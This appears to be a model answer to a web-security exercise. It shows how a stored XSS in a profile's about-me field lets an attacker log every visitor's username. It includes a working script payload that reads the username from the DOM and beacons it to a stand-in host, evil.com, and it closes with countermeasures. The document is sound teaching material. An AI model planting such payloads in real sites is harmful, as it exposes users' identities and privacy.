**Answer – A.md**  

---  

### 1. Threat model and assumptions  

| Item | Assumption (based on the problem statement) |
|------|---------------------------------------------|
| **XSS vector** | Eve can store arbitrary *HTML* in the *about‑me* field of her profile. The field is rendered *unescaped* when another user views her profile, i.e. a *persistent (stored) XSS* vulnerability exists. |
| **Same‑origin policy** | The profile page is served from `https://friendly.com`. Any script injected by Eve runs with the **origin `friendly.com`**, so it can freely read any DOM element that belongs to the same page. |
| **Username visibility** | When a user is logged‑in, his/her username is displayed in a predictable DOM element (e.g. `<span id="username">alice</span>`). The element is present in the page *before* the attacker’s script executes. |
| **Network egress** | The attacker controls a server `https://evil.com` that can receive HTTP requests from the victim’s browser (no outbound filtering). |
| **No CSP / X‑Content‑Type‑Options** | No Content‑Security‑Policy or other defenses that would block `<script>` execution or the loading of external resources. |

Under these assumptions the malicious script can (a) read the currently logged‑in user’s username from the DOM and (b) send it to Eve’s server, thereby learning **who visited the profile**.

---

### 2. Attack construction  

1. **Payload creation** – Eve writes a snippet of JavaScript and embeds it inside her *about‑me* field, e.g.:

   ```html
   <script>
     // 1. Locate the element that holds the logged‑in username
     var user = document.querySelector('#username')?.textContent
               || document.querySelector('.user-name')?.innerText
               || 'unknown';

     // 2. Exfiltrate the value to Eve’s server (image beacon)
     var img = new Image();
     img.src = 'https://evil.com/collect?u=' + encodeURIComponent(user);
   </script>
   ```

   The exact selector (`#username`, `.user-name`, etc.) is determined by inspecting the page source once (the attacker can view her own profile while logged‑in).  

2. **Persistence** – Because the *about‑me* field is stored in the database, the script is **persistently** delivered to **every visitor** of Eve’s profile.  

3. **Execution flow on the victim’s browser**  

   * The victim requests `https://friendly.com/profile/eve`.  
   * The server returns the HTML of Eve’s profile, which now contains the `<script>` block above.  
   * The browser parses the page, executes the injected script **as if it were part of friendly.com**.  

4. **Data leakage**  

   * The script reads the text content of the element that displays the logged‑in username (`user`).  
   * It creates a new `Image` object whose `src` points to Eve’s server, embedding the username as a query‑string parameter.  
   * The browser issues an HTTP GET request to `https://evil.com/collect?u=alice` (or whatever the username is).  
   * Eve’s server logs the request and therefore records **the exact username of the visitor**.  

5. **Result** – By simply watching the logs of her own server, Eve obtains a complete list of usernames that have visited her profile, violating the privacy guarantee that “a user cannot know who visited his profile”.

---

### 3. Why the attack works (rigorous reasoning)

1. **Script runs in the same origin**  
   * The `<script>` element is part of the HTML response from `friendly.com`. Consequently, the **origin of the executing script is `friendly.com`** (same scheme, host, and port).  
   * The Same‑Origin Policy (SOP) *does not* block a script from accessing other DOM elements belonging to the same page, regardless of which user generated them.  

2. **DOM visibility of the username**  
   * The username is rendered on the page for the logged‑in user. Since the page is built on the server side (or via client‑side templating) *before* the attacker’s script is executed, the element already exists in the DOM.  
   * JavaScript can query the DOM via `document.querySelector` (or other DOM APIs) and read the `textContent`/`innerText` of that element, obtaining the clear‑text username.  

3. **Exfiltration channel**  
   * The attacker creates an **image beacon** (or could use `fetch`, `XMLHttpRequest`, `navigator.sendBeacon`, etc.). Browsers allow loading external resources from any origin, **unless blocked by CSP** – which we assumed is not present.  
   * The GET request to `evil.com` contains the username in the URL; the request is sent automatically by the browser and is *observable* by Eve. No user interaction is needed after the page loads.  

4. **Persistence guarantees coverage**  
   * Because the malicious HTML is stored in Eve’s profile, **every future request** to view that profile will contain the same `<script>`.  
   * Thus the attack automatically gathers the usernames of *all* visitors without further effort.  

---

### 4. Variations and robustness  

| Variation | How it is handled |
|-----------|-------------------|
| **Different DOM structures** | The script can test several selectors (`#username`, `.user-name`, `meta[name=username]`, etc.) and fall back to `"unknown"` if none match. |
| **CSRF token in request** | The attacker does not need to *modify* server state; a simple GET request suffices. A CSRF token is irrelevant. |
| **Content‑Security‑Policy that only allows scripts from `self`** | The attack still works because the malicious script is *inline* and therefore part of `self`. Only a **strict CSP that disallows `unsafe-inline`** would block it. |
| **HTTP‑Only flag on cookies** | Not required, because the script does **not** need the session cookie; it reads data already rendered on the page. |

---

### 5. Counter‑measures (brief, for completeness)

| Defense | Effect on the attack |
|---------|----------------------|
| **Proper output encoding / HTML escaping** of user‑supplied fields (e.g., the *about‑me* section) | Eliminates the ability to inject `<script>` tags → attack prevented. |
| **Content‑Security‑Policy** with `script-src 'self'` *and* `object-src 'none'` **plus** `script-src 'self' 'nonce-…'` (disallowing `unsafe-inline`) | Inline `<script>` tags are blocked; the payload never executes. |
| **Separate the username from the DOM** (e.g., render it via an image generated on the server) | The script cannot read the username as plain text. |
| **Sub‑resource integrity (SRI)** for any external scripts | Not directly relevant here, but part of a defence‑in‑depth strategy. |
| **Regular security testing** (e.g., automated XSS scanners) | Detects the stored XSS before deployment. |

---

### 6. Conclusion  

By exploiting the stored XSS vulnerability in the *about‑me* field, Eve can inject a JavaScript payload that runs in the context of `friendly.com`, reads the logged‑in user’s displayed username from the DOM, and silently sends it to a server under her control. Each visit to Eve’s profile triggers the same payload, thereby allowing her to compile a complete list of usernames of every visitor – a direct breach of the promised privacy property. This attack is feasible under the given assumptions and demonstrates how a seemingly harmless XSS vector can be leveraged for **privacy violation**.  